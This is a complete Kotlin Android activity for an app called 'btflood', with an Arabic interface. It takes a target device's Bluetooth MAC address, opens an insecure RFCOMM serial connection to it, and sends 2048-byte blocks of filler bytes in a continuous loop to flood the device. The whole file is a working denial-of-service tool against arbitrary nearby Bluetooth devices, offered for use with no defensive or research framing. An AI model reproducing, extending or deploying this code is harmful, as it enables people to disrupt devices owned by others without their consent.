package com.example.btflood

import android.Manifest
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothSocket
import android.os.Build
import android.os.Bundle
import android.widget.Button
import android.widget.EditText
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import java.io.OutputStream
import java.util.UUID
import kotlin.concurrent.thread

class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView
    private lateinit var logText: TextView
    private lateinit var macInput: EditText
    private lateinit var startBtn: Button
    private lateinit var stopBtn: Button

    private val adapter: BluetoothAdapter? = BluetoothAdapter.getDefaultAdapter()
    private var isFlooding = false

    private val SPP_UUID: UUID = UUID.fromString("00001101-0000-1000-8000-00805F9B34FB")

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        statusText = findViewById(R.id.statusText)
        logText = findViewById(R.id.logText)
        macInput = findViewById(R.id.macInput)
        startBtn = findViewById(R.id.startBtn)
        stopBtn = findViewById(R.id.stopBtn)

        requestPermissions()

        startBtn.setOnClickListener {
            val mac = macInput.text.toString().trim()
            if (mac.isEmpty()) {
                statusText.text = "الحالة: أدخل عنوان MAC أولاً"
                return@setOnClickListener
            }
            startFlood(mac)
        }

        stopBtn.setOnClickListener {
            isFlooding = false
            statusText.text = "الحالة: تم إيقاف الإغراق"
            logText.text = "السجل: تم الإيقاف"
        }
    }

    private fun requestPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            ActivityCompat.requestPermissions(
                this,
                arrayOf(
                    Manifest.permission.BLUETOOTH_SCAN,
                    Manifest.permission.BLUETOOTH_CONNECT
                ),
                1
            )
        } else {
            ActivityCompat.requestPermissions(
                this,
                arrayOf(Manifest.permission.ACCESS_FINE_LOCATION),
                1
            )
        }
    }

    private fun startFlood(mac: String) {
        if (isFlooding) return

        val device: BluetoothDevice? = try {
            adapter?.getRemoteDevice(mac)
        } catch (e: IllegalArgumentException) {
            statusText.text = "الحالة: عنوان MAC غير صحيح"
            return
        }

        if (device == null) {
            statusText.text = "الحالة: البلوتوث غير متاح"
            return
        }

        isFlooding = true
        startBtn.isEnabled = false
        stopBtn.isEnabled = true
        statusText.text = "الحالة: جاري الإغراق..."
        logText.text = "السجل: بدء الإغراق على $mac"

        thread {
            try {
                val socket: BluetoothSocket =
                    device.createInsecureRfcommSocketToServiceRecord(SPP_UUID)

                adapter?.cancelDiscovery()
                socket.connect()

                val output: OutputStream = socket.outputStream
                val payload = ByteArray(2048) { 0x41 }

                var count = 0
                while (isFlooding) {
                    try {
                        output.write(payload)
                        output.flush()
                        count++
                        if (count % 100 == 0) {
                            runOnUiThread {
                                logText.text = "السجل: أُرسلت $count دفعة"
                            }
                        }
                    } catch (e: Exception) {
                        break
                    }
                }

                socket.close()
            } catch (e: Exception) {
                runOnUiThread {
                    statusText.text = "الحالة: فشل الاتصال - ${e.message}"
                }
            } finally {
                runOnUiThread {
                    isFlooding = false
                    startBtn.isEnabled = true
                    stopBtn.isEnabled = false
                }
            }
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        isFlooding = false
    }
}
